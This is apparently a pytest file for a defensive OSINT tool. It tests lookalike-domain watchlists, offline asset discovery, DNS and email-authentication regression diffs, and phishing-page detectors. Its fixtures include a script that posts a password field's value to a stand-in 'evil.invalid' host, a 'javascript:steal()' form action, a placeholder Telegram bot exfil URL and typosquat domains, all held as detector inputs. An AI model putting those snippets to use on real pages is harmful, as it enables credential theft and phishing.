"""Wave 12 osint_defense D4 push: offline corpus discovery, permutation
watchlist, snapshot differential, and detector gaps found by probing.

Defensive only, offline: discovery runs over an operator-supplied seed
corpus (CT dump, zone export, sitemap/robots, crawl/log text) -- nothing
is fetched, resolved, registered or generated for deception.  The
watchlist is a monitoring list intersected with the corpus, never a
registration/lookup action.
"""
from __future__ import annotations

import json


def kinds(findings):
    return {f.metadata.get("kind") for f in findings}


# ------------------------------------------------------------- watchlist
def test_watchlist_permutation_techniques_bounded_deduped():
    from app.osint_defense import generate_lookalike_watchlist

    watch = generate_lookalike_watchlist(["corp.example"], limit=500)
    domains = [w["domain"] for w in watch]
    assert len(domains) == len(set(domains)) <= 500
    assert "corp.example" not in domains
    techniques = {w["technique"] for w in watch}
    assert {"omission", "transposition", "doubling", "keyboard-adjacent",
            "hyphen-keyword", "tld-swap", "homoglyph"} <= techniques
    assert "cop.example" in domains          # omission
    assert "crop.example" in domains         # transposition
    assert "corpp.example" in domains        # doubling
    assert "xorp.example" in domains         # keyboard-adjacent
    assert "corp-login.example" in domains   # hyphen-keyword
    assert "corp.example.net" not in domains
    assert any(d.startswith("corp.") and d != "corp.example"
               for d in domains)             # tld-swap
    # bounded + deterministic
    assert generate_lookalike_watchlist(["corp.example"], limit=10) == \
        generate_lookalike_watchlist(["corp.example"], limit=10)
    assert len(generate_lookalike_watchlist(["corp.example"], limit=10)) == 10


# ------------------------------------------------------------- discovery
CORPUS_BAD = {
    "ct_entries": [
        {"common_name": "jenkins.corp.example",
         "name_value": "jenkins.corp.example\n*.corp.example"},
        {"common_name": "corp-login.example",
         "name_value": "corp-login.example"},
    ],
    "texts": [
        "mirror at https://files.evil.invalid/corp/login and "
        "http://corp.example/old-login ; collector "
        "https://api.telegram.org/bot123456:FAKEFAKEFAKE/sendMessage ; "
        "also see www.corp.example and unrelated-site.org",
    ],
}


def test_discovery_from_seed_corpus():
    from app.osint_defense import discover_assets

    findings, inventory = discover_assets(
        CORPUS_BAD, owned_domains=["corp.example"])
    found = kinds(findings)
    assert "discovered-lookalike-domain" in found
    assert "discovered-sensitive-subdomain" in found
    assert "discovered-wildcard-san" in found
    assert "discovered-brand-on-foreign-host" in found
    assert "discovered-exfil-endpoint-in-corpus" in found
    assert "discovered-cleartext-brand-url" in found
    # inventory is the discovered asset graph, classified
    assert "jenkins.corp.example" in inventory["owned_subdomains"]
    assert "corp-login.example" in inventory["lookalikes"]
    assert inventory["watchlist_size"] > 0
    assert inventory["intel_version"]
    # token never reproduced
    blob = json.dumps([f.evidence + f.title for f in findings])
    assert "FAKEFAKEFAKE" not in blob
    assert all(f.tier == "observed" for f in findings)


def test_discovery_supplied_candidate_not_rediscovered():
    from app.osint_defense import discover_assets

    findings, _ = discover_assets(
        {"texts": ["see https://corp-login.example/"]},
        owned_domains=["corp.example"],
        supplied_candidates=["corp-login.example"])
    assert "discovered-lookalike-domain" not in kinds(findings)


def test_discovery_clean_corpus_no_findings():
    from app.osint_defense import discover_assets

    findings, inventory = discover_assets(
        {"ct_entries": [{"common_name": "www.corp.example",
                         "name_value": "www.corp.example\ncorp.example"}],
         "texts": ["https://www.corp.example/about and "
                   "https://partner-vendor.example/docs"]},
        owned_domains=["corp.example"])
    assert [f for f in findings if f.severity.value != "INFO"] == []
    assert inventory["lookalikes"] == []


def test_discovery_dns_takeover_mailcapable_dangling_wildcard_mx_cname():
    from app.osint_defense import discover_assets

    corpus = {"dns": {"domain": "corp.example", "inventory_complete": True,
                      "records": [
        {"type": "CNAME", "name": "blog.corp.example",
         "value": "corp-blog.github.io"},
        {"type": "CNAME", "name": "old.corp.example",
         "value": "gone.corp.example"},
        {"type": "A", "name": "*.corp.example", "value": "203.0.113.9"},
        {"type": "MX", "name": "corp.example",
         "value": "10 mail-alias.corp.example"},
        {"type": "CNAME", "name": "mail-alias.corp.example",
         "value": "mail.corp.example"},
        {"type": "A", "name": "mail.corp.example", "value": "203.0.113.10"},
        {"type": "MX", "name": "corp-login.example",
         "value": "10 mx.corp-login.example"},
        {"type": "TXT", "name": "corp-login.example",
         "value": "v=spf1 -all"},
    ]}}
    findings, inventory = discover_assets(
        corpus, owned_domains=["corp.example"])
    found = kinds(findings)
    assert "discovered-takeover-prone-cname" in found
    assert "discovered-lookalike-mail-capable" in found
    assert "dns-dangling-cname" in found
    assert "dns-wildcard-record" in found
    assert "mx-points-to-cname" in found
    assert inventory["dependencies"]  # edge list present


def test_discovery_bundle_integration_and_paths(tmp_path):
    from app.osint_defense import (analyze_osint_defense,
                                   analyze_osint_defense_paths)

    result = analyze_osint_defense({
        "owned_domains": ["corp.example"], "corpus": CORPUS_BAD})
    assert "discovered-lookalike-domain" in kinds(result.findings)
    assert result.discovery["lookalikes"]
    assert result.summary["discovery"]["lookalikes"] >= 1
    assert "discovery" in result.to_dict()

    (tmp_path / "sitemap.xml").write_text(
        "<urlset><url><loc>https://corp-login.example/</loc></url>"
        "<url><loc>https://www.corp.example/</loc></url></urlset>")
    (tmp_path / "robots.txt").write_text(
        "User-agent: *\nDisallow: /admin/\n"
        "Sitemap: https://vault.corp.example/sitemap.xml\n")
    by_path = analyze_osint_defense_paths(
        [str(tmp_path)], owned_domains=["corp.example"])
    assert "discovered-lookalike-domain" in kinds(by_path.findings)
    assert "discovered-sensitive-subdomain" in kinds(by_path.findings)


# ----------------------------------------------------------- differential
BASE = {
    "ct_entries": [{"common_name": "www.corp.example",
                    "name_value": "www.corp.example"}],
    "texts": ["https://www.corp.example/ https://cdn.vendor.example/a.js"],
    "dns": {"domain": "corp.example", "inventory_complete": True,
            "records": [
        {"type": "MX", "name": "corp.example",
         "value": "10 mail.corp.example"},
        {"type": "TXT", "name": "corp.example",
         "value": "v=spf1 include:_spf.corp.example -all"},
        {"type": "TXT", "name": "_dmarc.corp.example",
         "value": "v=DMARC1; p=reject; pct=100; "
                  "rua=mailto:dmarc@corp.example"},
        {"type": "TXT", "name": "sel1._domainkey.corp.example",
         "value": "v=DKIM1; k=rsa; p=" + "A" * 400},
        {"type": "TXT", "name": "_mta-sts.corp.example",
         "value": "v=STSv1; id=1"},
    ], "mta_sts_policy": "version: STSv1\nmode: enforce\n"
                         "mx: mail.corp.example\nmax_age: 604800"},
}
CURRENT = {
    "ct_entries": [
        {"common_name": "www.corp.example",
         "name_value": "www.corp.example"},
        {"common_name": "corp-secure.example",
         "name_value": "corp-secure.example"},
        {"common_name": "grafana.corp.example",
         "name_value": "grafana.corp.example"},
    ],
    "texts": ["https://www.corp.example/ https://cdn.vendor.example/a.js "
              "https://tracker.newvendor.example/pixel.js"],
    "dns": {"domain": "corp.example", "inventory_complete": True,
            "records": [
        {"type": "MX", "name": "corp.example",
         "value": "10 mail.corp.example"},
        {"type": "CNAME", "name": "promo.corp.example",
         "value": "corp-promo.s3.amazonaws.com"},
        {"type": "TXT", "name": "corp.example",
         "value": "v=spf1 include:_spf.corp.example ~all"},
        {"type": "TXT", "name": "_dmarc.corp.example",
         "value": "v=DMARC1; p=none; pct=50; "
                  "rua=mailto:dmarc@corp.example"},
        {"type": "TXT", "name": "_mta-sts.corp.example",
         "value": "v=STSv1; id=2"},
        {"type": "MX", "name": "corp-secure.example",
         "value": "10 mx.corp-secure.example"},
    ], "mta_sts_policy": "version: STSv1\nmode: testing\n"
                         "mx: mail.corp.example\nmax_age: 604800"},
}


def test_differential_new_assets_and_auth_regressions():
    from app.osint_defense import analyze_osint_differential

    findings, summary = analyze_osint_differential(
        BASE, CURRENT, owned_domains=["corp.example"])
    found = kinds(findings)
    assert "diff-new-lookalike-domain" in found
    assert "diff-new-sensitive-subdomain" in found
    assert "diff-new-takeover-prone-cname" in found
    assert "diff-new-third-party-dependency" in found
    assert "diff-dmarc-regression" in found
    assert "diff-spf-regression" in found
    assert "diff-dkim-selector-removed" in found
    assert "diff-mta-sts-regression" in found
    assert summary["new_lookalikes"] == ["corp-secure.example"]


def test_differential_identical_snapshots_silent_and_bundle():
    from app.osint_defense import (analyze_osint_defense,
                                   analyze_osint_differential)

    findings, _ = analyze_osint_differential(
        BASE, BASE, owned_domains=["corp.example"])
    assert findings == []
    # improvements are not regressions
    findings, _ = analyze_osint_differential(
        CURRENT, BASE, owned_domains=["corp.example"])
    assert not any(k.startswith("diff-") and "regression" in k
                   for k in kinds(findings))
    result = analyze_osint_defense({
        "owned_domains": ["corp.example"],
        "baseline_corpus": BASE, "corpus": CURRENT})
    assert "diff-new-lookalike-domain" in kinds(result.findings)


def test_differential_lookalike_became_mail_capable():
    from app.osint_defense import analyze_osint_differential

    base = {"texts": ["https://corp-login.example/ parked"]}
    current = {"texts": ["https://corp-login.example/"],
               "dns": {"records": [
                   {"type": "MX", "name": "corp-login.example",
                    "value": "10 mx.corp-login.example"}]}}
    findings, _ = analyze_osint_differential(
        base, current, owned_domains=["corp.example"])
    assert "diff-lookalike-became-mail-capable" in kinds(findings)
    assert "diff-new-lookalike-domain" not in kinds(findings)


# ------------------------------------------------------- detector gaps
def test_page_javascript_action_and_no_form_exfil_and_meta_refresh():
    from app.osint_defense import analyze_page_html

    js_action = analyze_page_html(
        '<form action="javascript:steal()" method="post">'
        '<input type="password" name="p"></form>',
        name="a.html", page_host="corp.example",
        owned_domains=["corp.example"])
    assert "credential-form-javascript-action" in kinds(js_action)

    no_form = analyze_page_html(
        '<input type="password" id="pw"><script>'
        'fetch("https://collect.evil.invalid/x",{method:"POST",'
        'body:document.getElementById("pw").value})</script>',
        name="b.html", page_host="corp.example",
        owned_domains=["corp.example"])
    assert "credential-input-exfil-script" in kinds(no_form)

    refresh = analyze_page_html(
        '<meta http-equiv="refresh" content="0;url='
        'https://corp-login.example/verify">'
        '<form action="/login" method="post">'
        '<input type="password" name="p"></form>',
        name="c.html", page_host="corp.example",
        owned_domains=["corp.example"])
    assert "credential-page-meta-refresh-external" in kinds(refresh)

    # traps: JS action without password, refresh to owned host
    benign = analyze_page_html(
        '<meta http-equiv="refresh" content="5;url='
        'https://www.corp.example/home">'
        '<form action="javascript:void(0)"><input type="text" name="q">'
        "</form>",
        name="d.html", page_host="corp.example",
        owned_domains=["corp.example"])
    assert not [f for f in benign
                if f.severity.value in ("MEDIUM", "HIGH", "CRITICAL")]


def test_mta_sts_mx_mismatch_and_caa_malformed():
    from app.osint_defense import analyze_email_auth

    findings, _ = analyze_email_auth({
        "domain": "corp.example", "inventory_complete": True,
        "mta_sts_policy": "version: STSv1\nmode: enforce\n"
                          "mx: other-mail.example\nmax_age: 604800",
        "records": [
            {"type": "MX", "name": "corp.example",
             "value": "10 mail.corp.example"},
            {"type": "TXT", "name": "corp.example",
             "value": "v=spf1 -all"},
            {"type": "CAA", "name": "corp.example",
             "value": "0 issue letsencrypt.org"},   # unquoted = malformed
        ]})
    found = kinds(findings)
    assert "mta-sts-mx-mismatch" in found
    assert "caa-malformed" in found

    ok, _ = analyze_email_auth({
        "domain": "corp.example", "inventory_complete": True,
        "mta_sts_policy": "version: STSv1\nmode: enforce\n"
                          "mx: *.corp.example\nmax_age: 604800",
        "records": [
            {"type": "MX", "name": "corp.example",
             "value": "10 mail.corp.example"},
            {"type": "TXT", "name": "corp.example",
             "value": "v=spf1 -all"},
            {"type": "CAA", "name": "corp.example",
             "value": '0 issue "letsencrypt.org"'},
            {"type": "CAA", "name": "corp.example",
             "value": '0 iodef "mailto:security@corp.example"'},
        ]})
    assert "mta-sts-mx-mismatch" not in kinds(ok)
    assert "caa-malformed" not in kinds(ok)


def test_catalog_registers_wave12_osint_checks():
    from app.check_catalog import CheckCatalog

    catalog = CheckCatalog()
    for cid in ("discovered-lookalike-domain",
                "discovered-sensitive-subdomain",
                "discovered-takeover-prone-cname",
                "discovered-lookalike-mail-capable",
                "discovered-brand-on-foreign-host",
                "discovered-exfil-endpoint-in-corpus",
                "discovered-cleartext-brand-url",
                "discovered-wildcard-san",
                "dns-dangling-cname", "dns-wildcard-record",
                "mx-points-to-cname", "mta-sts-mx-mismatch",
                "caa-malformed", "credential-form-javascript-action",
                "credential-input-exfil-script",
                "credential-page-meta-refresh-external",
                "diff-new-lookalike-domain",
                "diff-new-sensitive-subdomain",
                "diff-new-takeover-prone-cname",
                "diff-new-third-party-dependency",
                "diff-lookalike-became-mail-capable",
                "diff-dmarc-regression", "diff-spf-regression",
                "diff-dkim-selector-removed", "diff-mta-sts-regression"):
        check = catalog.get(cid)
        assert check is not None and check.lane == "osint_defense", cid
